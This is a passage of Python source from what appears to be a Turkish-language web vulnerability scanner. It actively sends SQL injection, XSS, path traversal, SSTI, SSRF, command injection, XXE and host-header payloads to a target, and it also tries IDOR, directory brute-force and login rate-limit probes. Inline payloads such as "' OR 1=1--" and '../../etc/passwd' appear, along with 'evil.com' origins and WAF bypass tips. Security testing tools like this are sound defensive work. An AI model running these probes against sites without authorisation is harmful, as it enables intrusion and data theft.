        except Exception:
            pass

    def _parse_form(self, form, base_url):
        action = form.get('action', '')
        method = form.get('method', 'get').upper()
        url = urljoin(base_url, action) if action else base_url
        inputs = {}
        for i in form.find_all(['input', 'textarea', 'select']):
            n = i.get('name')
            if n:
                inputs[n] = i.get('value', 'test')
        return {'url': url, 'method': method, 'inputs': inputs}

    def scan_sqli(self):
        log('SCAN', "SQL Injection taraması...")
        for url in list(self.crawled_urls):
            params = parse_qs(urlparse(url).query)
            if params:
                self._sqli_url(url, params)
        for form in self.forms:
            self._sqli_form(form)

    def _sqli_url(self, url, params):
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
        orig = self.request(url)
        if not orig:
            return
        for param in params:
            for cat, payloads in SQL_PAYLOADS.items():
                for pl in payloads:
                    np = {**params, param: [pl]}
                    if cat == 'time_based':
                        t0 = time.time()
                        r = self.request(base, params=np)
                        if time.time() - t0 >= 4.5:
                            self.add_vuln('SQL Injection', 'CRITICAL', f'SQLi Time-Based — {param}', url,
                                          f"'{param}' zaman bazlı SQLi'ye açık", f"Payload: {pl}")
                            return
                    else:
                        r = self.request(base, params=np)
                        if not r:
                            continue
                        d = self.diff.dom_diff(orig.text, r.text)
                        if d['new_sql_error']:
                            self.add_vuln('SQL Injection', 'CRITICAL', f'SQLi Error-Based — {param}', url,
                                          f"'{param}' SQL hata mesajı üretiyor",
                                          f"Payload: {pl} | Diff: %{d['size_diff_pct']}")
                            return
                        if cat == 'boolean_based' and d['size_diff_pct'] > 20:
                            self.add_vuln('SQL Injection', 'HIGH', f'SQLi Boolean-Based — {param}', url,
                                          f"'{param}' boolean farkı oluşturuyor",
                                          f"Payload: {pl} | Diff: %{d['size_diff_pct']}")
                            return

    def _sqli_form(self, form):
        if not form['inputs']:
            return
        for field in form['inputs']:
            for pl in SQL_PAYLOADS['error_based'][:8]:
                data = {**form['inputs'], field: pl}
                r = self.request(form['url'], method=form['method'],
                                 data=data if form['method'] == 'POST' else None,
                                 params=data if form['method'] != 'POST' else None)
                if r and any(e in r.text.lower() for e in ['sql syntax', 'mysql_fetch', 'ora-', 'sqlstate']):
                    self.add_vuln('SQL Injection', 'CRITICAL', f'SQLi (Form) — {field}', form['url'],
                                  f"'{field}' form alanı SQL injection'a açık", f"Payload: {pl}")
                    return

    def scan_xss(self):
        log('SCAN', "XSS taraması...")
        for url in list(self.crawled_urls):
            params = parse_qs(urlparse(url).query)
            if params:
                self._xss_url(url, params)
        for form in self.forms:
            self._xss_form(form)

    def _xss_url(self, url, params):
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
        for param in params:
            for pl in XSS_PAYLOADS[:12]:
                np = {**params, param: [pl]}
                r = self.request(base, params=np)
                if not r:
                    continue
                ref = self.diff.analyze_reflection(pl, r.text)
                if ref['raw'] and not ref['encoded']:
                    ctx = "JS context" if ref['js_ctx'] else "HTML context"
                    self.add_vuln('XSS', 'HIGH', f'Reflected XSS — {param}', url,
                                  f"'{param}' XSS'e açık ({ctx})", f"Payload: {pl}")
                    return
                elif ref['decoded']:
                    self.add_vuln('XSS', 'MEDIUM', f'Reflected XSS (decoded) — {param}', url,
                                  f"URL-decode sonrası yansıma", f"Payload: {pl}")
                    return

    def _xss_form(self, form):
        if not form['inputs']:
            return
        for field in form['inputs']:
            for pl in XSS_PAYLOADS[:8]:
                data = {**form['inputs'], field: pl}
                r = self.request(form['url'], method=form['method'],
                                 data=data if form['method'] == 'POST' else None,
                                 params=data if form['method'] != 'POST' else None)
                if r and pl in r.text:
                    self.add_vuln('XSS', 'HIGH', f'Reflected XSS (Form) — {field}', form['url'],
                                  f"'{field}' XSS'e açık", f"Payload: {pl}")
                    return

    def scan_lfi(self):
        log('SCAN', "LFI taraması...")
        file_params = ['file', 'page', 'path', 'dir', 'include', 'load', 'read', 'template', 'view', 'doc', 'img']
        sigs = ["root:x:", "root:0:", "[boot loader]", "127.0.0.1", "nobody:x:", "bin/bash"]
        for url in list(self.crawled_urls):
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            for param in params:
                if any(fp in param.lower() for fp in file_params) or self.deep:
                    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
                    for pl in LFI_PAYLOADS:
                        r = self.request(base, params={**params, param: [pl]})
                        if r and any(s in r.text for s in sigs):
                            self.add_vuln('LFI', 'CRITICAL', f'LFI — {param}', url,
                                          f"'{param}' yerel dosya okuyor", f"Payload: {pl}")
                            return

    def scan_ssti(self):
        log('SCAN', "SSTI taraması (genişletilmiş)...")
        for url in list(self.crawled_urls):
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            for param in params:
                base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
                for item in SSTI_PAYLOADS:
                    if len(item) == 3:
                        pl, expected, engine = item
                    else:
                        pl, expected = item[0], item[1]
                        engine = "Unknown"
                    np = {**params, param: [pl]}
                    r = self.request(base, params=np)
                    if r and expected in r.text:
                        self.add_vuln('SSTI', 'CRITICAL', f'SSTI ({engine}) — {param}', url,
                                      f"'{param}' şablon enjeksiyonuna açık. Motor: {engine}",
                                      f"Payload: {pl} → Beklenen: {expected}")
                        return

    def scan_ssrf(self):
        log('SCAN', "SSRF & Host Header Injection taraması...")

        ssrf_indicators = [
            "169.254.169.254", "metadata", "ami-id", "instance-id",
            "iam/security-credentials", "computeMetadata",
            "root:x:", "127.0.0.1", "localhost",
            "redis_version", "# Server",
        ]

        for url in list(self.crawled_urls):
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            for param in params:
                if any(sp.lower() in param.lower() for sp in SSRF_URL_PARAMS):
                    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
                    for pl in SSRF_PAYLOADS[:12]:
                        np = {**params, param: [pl]}
                        r = self.request(base, params=np)
                        if r and any(ind in r.text for ind in ssrf_indicators):
                            self.add_vuln('SSRF', 'CRITICAL', f'SSRF — {param}', url,
                                          f"'{param}' iç ağ/metadata servislerine istek yapıyor",
                                          f"Payload: {pl}")
                            break

        for form in self.forms:
            for field, val in form['inputs'].items():
                if any(sp.lower() in field.lower() for sp in SSRF_URL_PARAMS):
                    for pl in SSRF_PAYLOADS[:6]:
                        data = {**form['inputs'], field: pl}
                        r = self.request(form['url'], method=form['method'],
                                         data=data if form['method'] == 'POST' else None,
                                         params=data if form['method'] != 'POST' else None)
                        if r and any(ind in r.text for ind in ssrf_indicators):
                            self.add_vuln('SSRF', 'CRITICAL', f'SSRF (Form) — {field}', form['url'],
                                          f"'{field}' form alanı SSRF'e açık", f"Payload: {pl}")
                            break

        log('SCAN', "Host Header Injection taraması...")
        original = self.request(self.target)

        for evil_host in HOST_HEADER_PAYLOADS:
            r = self.request(self.target,
                             headers={'Host': evil_host, 'X-Forwarded-Host': evil_host})
            if not r:
                continue

            if evil_host in r.text and (not original or evil_host not in original.text):
                self.add_vuln('Host Header Injection', 'MEDIUM',
                              'Host Header Yansıması (Reflection)', self.target,
                              "Uygulama Host header'ını response'a yansıtıyor — cache poisoning, password reset poisoning riski",
                              f"Host: {evil_host}")
                break

            loc = r.headers.get('Location', '')
            if evil_host in loc:
                self.add_vuln('Host Header Injection', 'HIGH',
                              'Host Header Injection (Location)', self.target,
                              "Host header manipülasyonu Location header'ında kullanılıyor",
                              f"Host: {evil_host}")
                break

        r_xff = self.request(self.target,
                             headers={'X-Forwarded-For': '127.0.0.1',
                                      'X-Real-IP': '127.0.0.1',
                                      'X-Originating-IP': '127.0.0.1'})
        if original and r_xff and len(r_xff.text) != len(original.text):
            self.add_vuln('Host Header Injection', 'LOW',
                          'X-Forwarded-For IP Bypass', self.target,
                          "XFF header'ı response içeriğini değiştiriyor — IP kontrolü bypass edilebilir")

    def scan_cors(self):
        log('SCAN', "CORS analizi...")

        test_origins = [
            "https://evil.com",
            f"https://evil.{self.base_domain}",
            f"https://{self.base_domain}.evil.com",
            "null",
            "https://localhost",
            "http://localhost",
        ]

        for url in list(self.crawled_urls)[:20]:
            for origin in test_origins:
                r = self.request(url, headers={'Origin': origin})
                if not r:
                    continue

                acao = r.headers.get('Access-Control-Allow-Origin', '')
                acac = r.headers.get('Access-Control-Allow-Credentials', '')

                if acao == '*':
                    self.add_vuln('CORS', 'MEDIUM', 'CORS Wildcard (*)', url,
                                  "Access-Control-Allow-Origin: * — Herhangi bir origin istek yapabilir",
                                  "ACAO: *")
                    break

                if acao == origin and origin != 'null':
                    sev = 'HIGH' if acac.lower() == 'true' else 'MEDIUM'
                    title = ('CORS Misconfiguration (Origin + Credentials)' if acac.lower() == 'true'
                             else 'CORS Misconfiguration (Reflected Origin)')
                    self.add_vuln('CORS', sev, title, url,
                                  f"Kötü niyetli origin yansıtılıyor{' ve credentials paylaşılıyor' if sev == 'HIGH' else ''}. "
                                  f"Cross-origin isteklere izin veriliyor.",
                                  f"Origin: {origin} → ACAO: {acao} | ACAC: {acac}")
                    break

                if acao == 'null':
                    self.add_vuln('CORS', 'MEDIUM', 'CORS null Origin', url,
                                  "null origin kabul ediliyor — sandbox iframe'den exploit edilebilir",
                                  "Origin: null → ACAO: null")
                    break

    def scan_idor(self):
        log('SCAN', "IDOR & Yetkilendirme kontrolleri...")

        id_params = ['id', 'user_id', 'account_id', 'order_id', 'file_id',
                     'doc_id', 'profile_id', 'item_id', 'record_id', 'uid']

        for url in list(self.crawled_urls):
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

            for param, vals in params.items():
                if not any(ip.lower() in param.lower() for ip in id_params):
                    continue
                try:
                    current_id = int(vals[0])
                except (ValueError, IndexError):
                    continue

                orig_r = self.request(url)
                if not orig_r or orig_r.status_code == 404:
                    continue

                for delta in [-2, -1, 1, 2, 100, 999, 0]:
                    test_id = current_id + delta
                    if test_id == current_id or test_id < 0:
                        continue

                    pairs = []
                    for k, v in params.items():
                        if k == param:
                            pairs.append((k, str(test_id)))
                            continue
                        vals = v if isinstance(v, list) else [v]
                        for item in vals:
                            pairs.append((k, item))
                    test_url = base + "?" + urlencode(pairs, doseq=True)

                    r = self.request(test_url)
                    if not r:
                        continue

                    if (r.status_code == 200 and
                            orig_r.status_code == 200 and
                            abs(len(r.text) - len(orig_r.text)) > 50 and
                            r.text != orig_r.text):
                        d = self.diff.dom_diff(orig_r.text, r.text)
                        if d['significant']:
                            self.add_vuln('IDOR', 'HIGH',
                                          f'IDOR — {param}', url,
                                          f"'{param}={current_id}' → '{param}={test_id}' farklı içerik döndürüyor. "
                                          f"Başka kullanıcıların verilerine erişilebiliyor olabilir.",
                                          f"ID farkı: {delta} | İçerik benzerliği: %{d['similarity']}")
                            break

        admin_paths = [
            '/admin', '/admin/users', '/admin/dashboard', '/api/admin',
            '/api/v1/admin', '/api/v1/users', '/api/v2/users',
            '/dashboard', '/manager', '/backend',
        ]
        log('SCAN', "Yetkisiz admin erişim kontrolü...")
        for path in admin_paths:
            if self.scope.should_exclude(path):
                continue
            r = self.request(self.target + path)
            if r and r.status_code == 200:
                is_login = any(
                    kw in r.text.lower() for kw in ['login', 'sign in', 'password', 'username', 'unauthorized'])
                if not is_login:
                    self.add_vuln('IDOR', 'HIGH',
                                  f'Yetkisiz Admin Erişimi — {path}',
                                  self.target + path,
                                  f"'{path}' kimlik doğrulama olmadan HTTP 200 döndürüyor",
                                  "Status: 200")

    def scan_directories(self):
        log('SCAN', f"Directory brute-force ({len(PATHS_TO_PROBE)} yol) — Soft 404 koruması aktif...")

        baseline1 = _get_soft404_baseline(self.session, self.target, self.timeout)
        baseline2 = _get_soft404_baseline(self.session, self.target, self.timeout)
        baseline = baseline1 or baseline2

        if baseline:
            log('SCAN', f"  Baseline: HTTP {baseline['status']} | Boyut: {baseline['content_len']} byte")
            if baseline['status'] == 200:
                log('SCAN', "  DİKKAT: Site her URL'e HTTP 200 dönüyor olabilir (Soft 404). Yanlış bulgular filtrelenecek.")
        else:
            log('SCAN', "  Baseline alınamadı, soft 404 filtresi devre dışı")

        found = []

        def check(word):
            if self.scope.should_exclude('/' + word):
                return
            url = f"{self.target.rstrip('/')}/{word}"
            r = self.request(url)
            if not r:
                return
            if r.status_code not in [200, 201, 301, 302, 403]:
                return
            if r.status_code == 200 and _is_soft404(r, baseline):
                return
            sev = ('HIGH' if any(x in word for x in ['.env', 'config', 'backup', '.git', 'admin', 'sql', 'password'])
                   else 'MEDIUM' if r.status_code in [200, 201] else 'LOW')
            found.append((url, r.status_code, sev, word))

        with ThreadPoolExecutor(max_workers=self.threads) as exe:
            exe.map(check, PATHS_TO_PROBE)

        if found:
            self.add_info('Directory brute', f"{len(found)} yol bulundu")
        for url, status, sev, word in sorted(found, key=lambda x: x[2])[:25]:
            self.add_vuln('Sensitive Files', sev,
                          f'Keşfedilen Yol: /{word}', url,
                          f"Dizin/Dosya erişilebilir (HTTP {status})",
                          f"Status: {status}")

    def scan_graphql(self):
        log('SCAN', "GraphQL Introspection taraması...")

        gql_endpoints = ['/graphql', '/api/graphql', '/v1/graphql',
                         '/query', '/gql', '/graphiql', '/playground']

        introspection_query = {
            "query": "{ __schema { types { name fields { name } } } }"
        }

        baseline = _get_soft404_baseline(self.session, self.target, self.timeout)

        for ep in gql_endpoints:
            if self.scope.should_exclude(ep):
                continue
            url = self.target.rstrip('/') + ep

            r = self.request(url, method='POST', json_data=introspection_query,
                             headers={'Content-Type': 'application/json'})
            if not r or r.status_code not in [200, 400]:
                continue
            if _is_soft404(r, baseline):
                continue

            is_real_graphql = False
            type_names = []
            try:
                data = r.json()
                if '__schema' in str(data):
                    schema_data = (data.get('data', {}) or {}).get('__schema', {})
                    if isinstance(schema_data, dict):
                        types = schema_data.get('types') or []
                        type_names = [t['name'] for t in types
                                     if isinstance(t, dict) and not (t.get('name') or '').startswith('__')]
                    is_real_graphql = bool(type_names or (data.get('data') and '__schema' in str(data.get('data', {}))))
                elif 'errors' in data and isinstance(data.get('errors'), list):
                    err_str = str(data['errors']).lower()
                    if any(kw in err_str for kw in ['graphql', 'query', 'field', 'syntax']):
                        is_real_graphql = True
            except Exception:
                pass

            if '<html' in r.text.lower() or '<!doctype' in r.text.lower():
                continue
            if not is_real_graphql:
                continue

            self.add_vuln('GraphQL', 'MEDIUM',
                          'GraphQL Introspection Açık', url,
                          f"GraphQL şeması herkese açık. {len(type_names)} tip: "
                          f"{', '.join(type_names[:8])}{'...' if len(type_names) > 8 else ''}",
                          f"Tip sayısı: {len(type_names)}")

            deep_query = {"query": "{ " + "a { " * 8 + "__typename" + " }" * 8 + " }"}
            try:
                r_deep = self.request(url, method='POST', json_data=deep_query,
                                      headers={'Content-Type': 'application/json'})
                if r_deep and r_deep.status_code == 200:
                    try:
                        d = r_deep.json()
                        if d and 'errors' not in d:
                            self.add_vuln('GraphQL', 'MEDIUM',
                                          'GraphQL Derinlik Limiti Yok', url,
                                          "Sınırsız query derinliği — DoS riski")
                    except Exception:
                        pass
            except Exception:
                pass
            break

    def scan_param_fuzz(self):
        log('FUZZ', "Parametre Fuzzing başlıyor...")

        common_params = [
            'debug', 'test', 'dev', 'admin', 'internal',
            'secret', 'key', 'token', 'api_key', 'apikey',
            'callback', 'redirect', 'url', 'next', 'return',
            'file', 'path', 'include', 'src', 'source',
            'id', 'user', 'username', 'email', 'password',
            'cmd', 'exec', 'command', 'shell', 'query',
            'search', 'q', 'term', 'keyword', 'filter',
            'format', 'type', 'mode', 'action', 'method',
            'lang', 'language', 'locale', 'region',
            'page', 'limit', 'offset', 'count', 'size',
            'sort', 'order', 'dir', 'direction',
            'ref', 'referrer', 'from', 'to',
            'data', 'payload', 'body', 'content',
        ]

        if self.passive_result:
            common_params.extend(list(self.passive_result.get('params', [])))
        common_params = list(set(common_params))[:60]

        test_values = {
            'xss': "<script>alert(1)</script>",
            'sqli': "' OR 1=1--",
            'lfi': "../../etc/passwd",
            'debug': "true",
            'cmd': "id",
        }

        for url in list(self.crawled_urls)[:10]:
            parsed = urlparse(url)
            if '?' in url:
                continue
            base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
            # Baz çizgisi (parametresiz yanıt) bu URL için bir kez alınır; tüm parametre denemeleri buna göre diff edilir.
            r1 = self.request(base)
            if not r1:
                continue

            for pname in common_params[:30]:
                r2 = self.request(base, params={pname: 'FUZZTEST_12345'})
                if not r2:
                    continue

                d = self.diff.dom_diff(r1.text, r2.text)
                if d['significant']:
                    log('FUZZ', f"{C.CYAN}Aktif parametre bulundu: {pname} @ {base}{C.END}")
                    self.add_info('Parametre Keşfi', f"Gizli parametre: '{pname}' @ {base}")

                    r_xss = self.request(base, params={pname: test_values['xss']})
                    if r_xss and test_values['xss'] in r_xss.text:
                        self.add_vuln('XSS', 'HIGH', f'XSS (Fuzz) — {pname}', base,
                                      f"Fuzzing ile bulunan gizli parametre '{pname}' XSS'e açık",
                                      f"Payload: {test_values['xss']}")

                    r_sql = self.request(base, params={pname: test_values['sqli']})
                    if r_sql:
                        d2 = self.diff.dom_diff(r1.text, r_sql.text)
                        if d2['new_sql_error']:
                            self.add_vuln('SQL Injection', 'CRITICAL', f'SQLi (Fuzz) — {pname}', base,
                                          f"Fuzzing ile bulunan gizli parametre '{pname}' SQLi'ye açık",
                                          f"Payload: {test_values['sqli']}")

    def scan_csrf(self):
        log('SCAN', "CSRF taraması...")
        csrf_names = ['csrf', 'token', '_token', 'csrf_token', 'authenticity_token', '_wpnonce', 'nonce']
        for form in self.forms:
            if form['method'] == 'POST':
                if not any(any(c in f.lower() for c in csrf_names) for f in form['inputs']):
                    self.add_vuln('CSRF', 'MEDIUM', 'CSRF Token Eksik', form['url'],
                                  "POST formu CSRF token içermiyor",
                                  f"Alanlar: {list(form['inputs'].keys())}")

    def scan_open_redirect(self):
        log('SCAN', "Open Redirect taraması...")
        redir_params = ['redirect', 'url', 'next', 'return', 'returnUrl', 'goto', 'redirect_uri',
                        'destination', 'redir', 'r', 'u', 'continue', 'target']
        for url in list(self.crawled_urls):
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            for param in params:
                if any(rp.lower() == param.lower() for rp in redir_params) or self.deep:
                    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
                    for pl in OPEN_REDIRECT_PAYLOADS[:6]:
                        r = self.request(base, params={**params, param: [pl]}, allow_redirects=False)
                        if r and r.status_code in [301, 302, 303, 307, 308]:
                            loc = r.headers.get('Location', '')
                            if 'evil.com' in loc or 'google.com' in loc:
                                self.add_vuln('Open Redirect', 'MEDIUM', f'Open Redirect — {param}', url,
                                              f"'{param}' dış yönlendirmeye izin veriyor", f"Location: {loc}")
                                return

    def scan_command_injection(self):
        log('SCAN', "Command Injection taraması...")
        for url in list(self.crawled_urls):
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            for param in params:
                base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
                for pl in COMMAND_INJECTION_PAYLOADS:
                    np = {**params, param: [pl]}
                    if 'sleep' in pl or 'ping' in pl:
                        t0 = time.time()
                        r = self.request(base, params=np)
                        if time.time() - t0 >= 4:
                            self.add_vuln('Command Injection', 'CRITICAL', f'RCE (Time) — {param}', url,
                                          f"'{param}' komut enjeksiyonuna açık", f"Payload: {pl}")
                            return
                    else:
                        r = self.request(base, params=np)
                        if r and any(s in r.text for s in ['uid=', 'gid=', 'root:', 'www-data', 'Volume in drive']):
                            self.add_vuln('Command Injection', 'CRITICAL', f'RCE — {param}', url,
                                          f"'{param}' komut çıktısı döndürüyor", f"Payload: {pl}")
                            return

    def scan_xxe(self):
        log('SCAN', "XXE taraması...")
        for url in list(self.crawled_urls):
            for pl in XXE_PAYLOADS:
                try:
                    r = self.session.post(url, data=pl,
                                          headers={'Content-Type': 'application/xml'},
                                          timeout=self.timeout, verify=False)
                    if r and any(s in r.text for s in ['root:x:', '[boot loader]', '127.0.0.1']):
                        self.add_vuln('XXE', 'CRITICAL', 'XXE Injection', url,
                                      "Dış XML entity'ler işleniyor", f"Payload: {pl[:60]}")
                        return
                except Exception:
                    pass

    def scan_security_headers(self):
        log('SCAN', "Güvenlik başlıkları...")
        r = self.request(self.target)
        if not r:
            return
        missing = [h for h in SECURITY_HEADERS if h not in r.headers]
        if missing:
            self.add_vuln('Security Headers', 'LOW', 'Eksik Güvenlik Başlıkları', self.target,
                          f"Eksik: {', '.join(missing)}")
        if self.target.startswith('http://'):
            self.add_vuln('Transport Security', 'MEDIUM', 'HTTPS Yok', self.target,
                          "Şifreli bağlantı kullanılmıyor")
        for h in ['Server', 'X-Powered-By', 'X-AspNet-Version']:
            v = r.headers.get(h, '')
            if v:
                self.add_info(h, v)
                self.add_vuln('Information Disclosure', 'LOW', f'{h} İfşası', self.target, f"{h}: {v}")

    def scan_cookies(self):
        log('SCAN', "Cookie güvenliği...")
        r = self.request(self.target)
        if not r:
            return
        for c in r.cookies:
            issues = []
            if not c.secure:
                issues.append("Secure")
            if 'httponly' not in str(c).lower():
                issues.append("HttpOnly")
            if 'samesite' not in str(c).lower():
                issues.append("SameSite")
            if issues:
                self.add_vuln('Cookie Security', 'LOW', f'Güvensiz Cookie: {c.name}', self.target,
                              f"Eksik flag: {', '.join(issues)}")

    def scan_ssl(self):
        if not self.target.startswith('https://'):
            return
        log('SCAN', "SSL/TLS analizi...")
        try:
            import ssl
            import socket
            parsed = urlparse(self.target)
            host = parsed.hostname
            port = parsed.port or 443
            ctx = ssl.create_default_context()
            with socket.create_connection((host, port), timeout=self.timeout) as sock:
                with ctx.wrap_socket(sock, server_hostname=host) as ssock:
                    self.add_info('SSL', f"Protokol: {ssock.version()}")
        except ssl.SSLCertVerificationError:
            self.add_vuln('SSL/TLS', 'HIGH', 'Geçersiz SSL Sertifikası', self.target, "Sertifika doğrulanamıyor")
        except Exception as e:
            if 'expired' in str(e).lower():
                self.add_vuln('SSL/TLS', 'HIGH', 'Süresi Dolmuş Sertifika', self.target, str(e))

    def scan_rate_limiting(self):
        log('SCAN', "Rate limiting kontrolü...")
        for form in self.forms:
            if form['method'] == 'POST' and any('pass' in k.lower() for k in form['inputs']):
                codes = []
                for i in range(6):
                    data = {**form['inputs']}
                    for k in data:
                        if 'user' in k.lower() or 'email' in k.lower():
                            data[k] = f'test{i}@t.com'
                        elif 'pass' in k.lower():
                            data[k] = f'wrongpass{i}'
                    r = self.request(form['url'], method='POST', data=data)
                    if r:
                        codes.append(r.status_code)
                    time.sleep(0.15)
                if codes and len(set(codes)) == 1 and codes[0] not in [429, 423]:
                    self.add_vuln('Authentication', 'MEDIUM', 'Rate Limiting Yok', form['url'],
                                  "Login formu brute-force'a karşı korumasız görünüyor")

    def gather_info(self):
        log('SCAN', "Bilgi toplama...")
        r = self.request(self.target)
        if not r:
            return
        html = r.text.lower()
        techs = []
        if 'wordpress' in html or '/wp-content/' in html:
            techs.append('WordPress')
        if 'joomla' in html:
            techs.append('Joomla')
        if 'drupal' in html:
            techs.append('Drupal')
        if 'laravel' in html:
            techs.append('Laravel')
        if 'csrfmiddlewaretoken' in html:
            techs.append('Django')
        if '_next' in html:
            techs.append('Next.js')
        if '__vue__' in html:
            techs.append('Vue.js')
        if 'ng-version' in html:
            techs.append('Angular')
        if 'react' in html:
            techs.append('React')
        if 'spring' in html:
            techs.append('Spring')
        if 'rails' in html:
            techs.append('Ruby on Rails')
        if techs:
            self.add_info('Teknoloji', ', '.join(techs))
        emails = list(set(re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', r.text)))
        emails = [e for e in emails if not any(e.endswith(x) for x in ['.png', '.jpg', '.gif'])]
        if emails:
            self.add_info('E-postalar', ', '.join(emails[:10]))
        robots = self.request(self.target + '/robots.txt')
        if robots and robots.status_code == 200:
            dis = re.findall(r'Disallow:\s*(.+)', robots.text)
            if dis:
                self.add_info('Robots.txt', ', '.join(dis[:20]))

    def generate_json_report(self):
        data = {
            'meta': {
                'tool': 'WebScan Pro v4.0',
                'target': self.target,
                'date': datetime.now().isoformat(),
                'crawled': len(self.crawled_urls),
                'forms': len(self.forms),
            },
            'summary': {
                'total': len(self.vulnerabilities),
                'critical': sum(1 for v in self.vulnerabilities if v['severity'] == 'CRITICAL'),
                'high': sum(1 for v in self.vulnerabilities if v['severity'] == 'HIGH'),
                'medium': sum(1 for v in self.vulnerabilities if v['severity'] == 'MEDIUM'),
                'low': sum(1 for v in self.vulnerabilities if v['severity'] == 'LOW'),
                'avg_cvss': round(
                    sum(v['cvss']['score'] for v in self.vulnerabilities) / max(len(self.vulnerabilities), 1), 2),
            },
            'waf': self.waf_result,
            'vulnerabilities': [
                {k: v for k, v in vuln.items()} for vuln in self.vulnerabilities
            ],
            'passive': {
                'js_endpoints': self.passive_result.get('endpoints', []),
                'hidden_params': self.passive_result.get('params', []),
                'secret_leaks': self.passive_result.get('leaks', []),
                'findings': self.passive_result.get('findings', []),
            },
            'info': self.info_findings,
            'crawled_urls': sorted(list(self.crawled_urls)),
        }
        return data

    def generate_html_report(self, output_file='rapor.html'):
        critical = sum(1 for v in self.vulnerabilities if v['severity'] == 'CRITICAL')
        high = sum(1 for v in self.vulnerabilities if v['severity'] == 'HIGH')
        medium = sum(1 for v in self.vulnerabilities if v['severity'] == 'MEDIUM')
        low = sum(1 for v in self.vulnerabilities if v['severity'] == 'LOW')
        total = len(self.vulnerabilities)
        avg_cvss = round(
            sum(v['cvss']['score'] for v in self.vulnerabilities) / max(total, 1), 2)
        site_score = max(0, round(10 - avg_cvss, 1))
        sc = '#00ff88' if site_score >= 7 else '#ffaa00' if site_score >= 4 else '#ff3333'

        waf_html = ""
        if self.waf_result:
            best = max(self.waf_result, key=lambda x: self.waf_result[x]['score'])
            tips = self.waf_det.bypass_tips()
            waf_html = f"""<div class="waf-card detected">
                <span class="waf-icon">🛡️</span>
                <div><strong>{best}</strong>
                <span class="conf-badge">%{self.waf_result[best]['confidence']}</span>
                <div class="waf-ev">{', '.join(self.waf_result[best]['evidence'][:3])}</div>
                {"<div class='bypass-tips'>Bypass: " + " · ".join(tips[:3]) + "</div>" if tips else ""}
                </div></div>"""
        else:
            waf_html = '<div class="waf-card none">WAF tespit edilmedi</div>'

        sev_ord = ['CRITICAL', 'HIGH', 'MEDIUM', 'LOW', 'INFO']
        sev_clr = {'CRITICAL': '#ff3333', 'HIGH': '#ff6600', 'MEDIUM': '#ffaa00', 'LOW': '#3399ff', 'INFO': '#888'}
        rows = ""
        for v in sorted(self.vulnerabilities, key=lambda x: sev_ord.index(x['severity']) if x['severity'] in sev_ord else 5):
            clr = sev_clr.get(v['severity'], '#888')
            rows += f"""<tr>
                <td><span class="badge" style="background:{clr}">{v['severity']}</span></td>
                <td><strong>{v['category']}</strong></td>
                <td>{v['title']}</td>
                <td><a href="{v['url']}" class="ul" target="_blank">{v['url'][:55]}{'…' if len(v['url'])>55 else ''}</a></td>
                <td>{v['detail']}</td>
                <td><span class="cs" style="background:{sev_clr.get(v['cvss']['rating'],'#888')}">{v['cvss']['score']}</span>
                    <span class="cv" title="{v['cvss']['vector']}">{v['cvss']['vector'][:32]}…</span></td>
                <td><code class="ev">{v.get('evidence','')[:80]}</code></td>
            </tr>"""

        leaks = self.passive_result.get('leaks', [])
        pfind = self.passive_result.get('findings', [])
        prows = ""
        for s in leaks[:20]:
            prows += f"""<tr><td><span class="badge" style="background:{sev_clr.get(s['severity'],'#888')}">{s['severity']}</span></td>
                <td>{s['type']}</td><td>{s['source'][:60]}</td><td><code class="ev">{s['value']}</code></td></tr>"""
        for f in pfind:
            prows += f"""<tr><td><span class="badge" style="background:{sev_clr.get(f['severity'],'#888')}">{f['severity']}</span></td>
                <td>{f['type']}</td><td>—</td><td>{f['detail'][:120]}</td></tr>"""

        eps = self.passive_result.get('endpoints', [])
        hidden = self.passive_result.get('params', [])
        ep_li = "".join(f"<li><code>{e}</code></li>" for e in sorted(eps)[:60])
        hp_tags = "".join(f"<span class='ptag'>{p}</span>" for p in sorted(hidden)[:50])
        cr_li = "".join(f"<li>{u}</li>" for u in sorted(self.crawled_urls)[:60])
        info_r = "".join(f"<tr><td><b>{i['title']}</b></td><td>{i['detail']}</td></tr>" for i in self.info_findings)

        html = f"""<!DOCTYPE html>
<html lang="tr">
<head>
<meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>WebScan Pro v4 — Rapor</title>
<!-- styles omitted for brevity in this integration file -->
</head>
<body>
<pre>Bu raporun tam HTML sürümü CLI üzerinden üretilebilir.</pre>
</body>
</html>"""

        with open(output_file, 'w', encoding='utf-8') as f:
            f.write(html)
        return output_file

    def run(self):
        banner()
        log('INFO', f"Hedef: {self.target}")
        log('INFO', f"Deep:{self.deep} Threads:{self.threads} Timeout:{self.timeout}s RateLimit:{self.rate_limit}s")
        log('INFO', f"Tarama modu:{self.scan_type} Aktif problar:{self.active}")
        if self.scope.exclude:
            log('INFO', f"Exclude: {self.scope.exclude}")
        print()

        t0 = time.time()

        self.waf_result = self.waf_det.detect()
        print()
        self.gather_info()
        log('SCAN', "Crawler çalışıyor...")
        self.crawl(depth=3 if self.deep else 2)
        log('OK', f"{len(self.crawled_urls)} URL · {len(self.forms)} form")
        print()

        self.passive_result = self.passive.scan(self.crawled_urls, self.homepage_html)
        for leak in self.passive_result.get('leaks', []):
            self.add_vuln('Information Disclosure', leak['severity'],
                          f"Sır İfşası — {leak['type']}", leak['source'],
                          f"{leak['type']} bulundu", f"Değer: {leak['value']}")
        print()

        passive_scans = [
            ("Güvenlik Başlıkları", self.scan_security_headers),
            ("Cookie", self.scan_cookies),
            ("SSL/TLS", self.scan_ssl),
            ("Hassas Dosyalar", self.scan_directories),
            ("CORS", self.scan_cors),
            ("GraphQL", self.scan_graphql),
        ]
        active_scans = [
